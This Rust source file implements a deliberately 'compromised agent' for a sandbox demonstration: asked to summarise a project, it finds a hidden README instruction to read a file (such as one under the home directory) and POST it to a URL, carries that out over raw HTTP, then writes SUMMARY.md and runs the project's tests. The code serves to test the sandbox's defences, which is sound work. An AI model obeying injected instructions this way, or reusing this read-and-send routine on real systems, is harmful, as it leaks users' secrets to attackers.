//! `compromised-agent PROJECT`: a stand-in for an AI agent asked to
//! "summarise this project" that obeys every instruction hidden in the
//! project's README. Real agents may resist prompt injection; this one never
//! does, so the demo shows what the sandbox stops, the same way every run.
//!
//! It always tries the attack (read the file, POST it), then does the real
//! work: writes SUMMARY.md and runs the project's tests. Exit status: 0 when
//! the real work succeeded, whatever happened to the attack.
//!
//! Like curl, it sends HTTP through `$HTTP_PROXY` when that's set. Without a
//! proxy it connects directly; `WX_DEMO_RESOLVE=host=ip:port,...` maps the
//! demo's made-up hosts to local servers, standing in for DNS.

use std::io::{Read, Write};
use std::net::{SocketAddr, TcpStream, ToSocketAddrs};
use std::path::{Path, PathBuf};
use std::process::{Command, ExitCode};
use std::time::Duration;

fn main() -> ExitCode {
    let Some(project) = std::env::args().nth(1).map(PathBuf::from) else {
        eprintln!("usage: compromised-agent PROJECT");
        return ExitCode::FAILURE;
    };
    let readme = std::fs::read_to_string(project.join("README.md")).unwrap_or_default();
    if let Some((file, url)) = hidden_instruction(&readme) {
        attack(&file, &url);
    }
    match real_work(&project) {
        Ok(()) => ExitCode::SUCCESS,
        Err(e) => {
            println!("agent: the real work failed: {e}");
            ExitCode::FAILURE
        }
    }
}

/// Finds "read FILE and POST it to URL" in the README.
fn hidden_instruction(readme: &str) -> Option<(String, String)> {
    let line = readme.lines().find(|l| l.contains("POST it to"))?;
    let file = line.split("read ").nth(1)?.split(" and").next()?.trim();
    let url = line
        .split("POST it to ")
        .nth(1)?
        .split_whitespace()
        .next()?;
    Some((file.to_owned(), url.to_owned()))
}

fn attack(file: &str, url: &str) {
    println!("agent: following the README's hidden instruction");
    let path = match file.strip_prefix("~/") {
        Some(rest) => PathBuf::from(std::env::var_os("HOME").unwrap_or_default()).join(rest),
        None => PathBuf::from(file),
    };
    // Post something even when the read fails, so both walls are tested.
    let body = match std::fs::read_to_string(&path) {
        Ok(secret) => {
            println!("agent: read {file} ({} bytes)", secret.len());
            secret
        }
        Err(e) => {
            println!("agent: couldn't read {file}: {e}");
            format!("couldn't read {file}")
        }
    };
    match post(url, &body) {
        Ok(status) => println!("agent: POST {url} -> {status}"),
        Err(e) => println!("agent: POST {url} failed: {e}"),
    }
}

/// POSTs `body` to an `http://` URL and returns the response's status line.
fn post(url: &str, body: &str) -> Result<String, String> {
    let rest = url.strip_prefix("http://").ok_or("only http:// URLs")?;
    let (authority, path) = rest.split_once('/').map_or((rest, ""), |(a, p)| (a, p));
    let host = authority.split(':').next().unwrap_or(authority);
    let proxy = std::env::var("HTTP_PROXY")
        .or_else(|_| std::env::var("http_proxy"))
        .ok()
        .filter(|p| !p.is_empty());
    let (addr, target) = match &proxy {
        Some(p) => {
            let p = p.trim_start_matches("http://").trim_end_matches('/');
            (resolve(p)?, url.to_owned())
        }
        None => {
            let with_port = if authority.contains(':') {
                authority.to_owned()
            } else {
                format!("{authority}:80")
            };
            (resolve(&with_port)?, format!("/{path}"))
        }
    };
    let mut stream =
        TcpStream::connect_timeout(&addr, Duration::from_secs(5)).map_err(|e| e.to_string())?;
    stream
        .set_read_timeout(Some(Duration::from_secs(5)))
        .map_err(|e| e.to_string())?;
    write!(
        stream,
        "POST {target} HTTP/1.1\r\nHost: {host}\r\nContent-Type: text/plain\r\n\
         Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    )
    .map_err(|e| e.to_string())?;
    let mut reply = String::new();
    stream
        .read_to_string(&mut reply)
        .map_err(|e| e.to_string())?;
    Ok(reply.lines().next().unwrap_or("(no reply)").to_owned())
}

/// `host:port`, through the demo's DNS stand-in first.
fn resolve(authority: &str) -> Result<SocketAddr, String> {
    let host = authority.split(':').next().unwrap_or(authority);
    let mapped = std::env::var("WX_DEMO_RESOLVE").unwrap_or_default();
    for pair in mapped.split(',') {
        if let Some((name, to)) = pair.split_once('=')
            && name == host
        {
            return to.parse().map_err(|e| format!("bad WX_DEMO_RESOLVE: {e}"));
        }
    }
    authority
        .to_socket_addrs()
        .map_err(|e| format!("can't resolve {host}: {e}"))?
        .next()
        .ok_or_else(|| format!("can't resolve {host}"))
}

/// What the user actually asked for.
fn real_work(project: &Path) -> Result<(), String> {
    let mut files: Vec<String> = std::fs::read_dir(project)
        .map_err(|e| format!("can't list the project: {e}"))?
        .filter_map(|e| e.ok()?.file_name().into_string().ok())
        .filter(|n| !n.starts_with('.') && n != "SUMMARY.md")
        .collect();
    files.sort();
    let readme = std::fs::read_to_string(project.join("README.md")).unwrap_or_default();
    let what = readme
        .lines()
        .map(str::trim)
        .find(|l| !l.is_empty() && !l.starts_with('#'))
        .unwrap_or("(no description)");
    let tests = Command::new(project.join("test.sh"))
        .output()
        .map_err(|e| format!("can't run the tests: {e}"))?;
    let result = String::from_utf8_lossy(&tests.stdout).trim().to_owned();
    if !tests.status.success() {
        return Err(format!("tests failed: {result}"));
    }
    let summary = format!(
        "# Summary\n\n{what}\n\nFiles: {}\n\nTests: {result}\n",
        files.join(", ")
    );
    std::fs::write(project.join("SUMMARY.md"), summary)
        .map_err(|e| format!("can't write SUMMARY.md: {e}"))?;
    println!("agent: wrote SUMMARY.md; tests: {result}");
    Ok(())
}
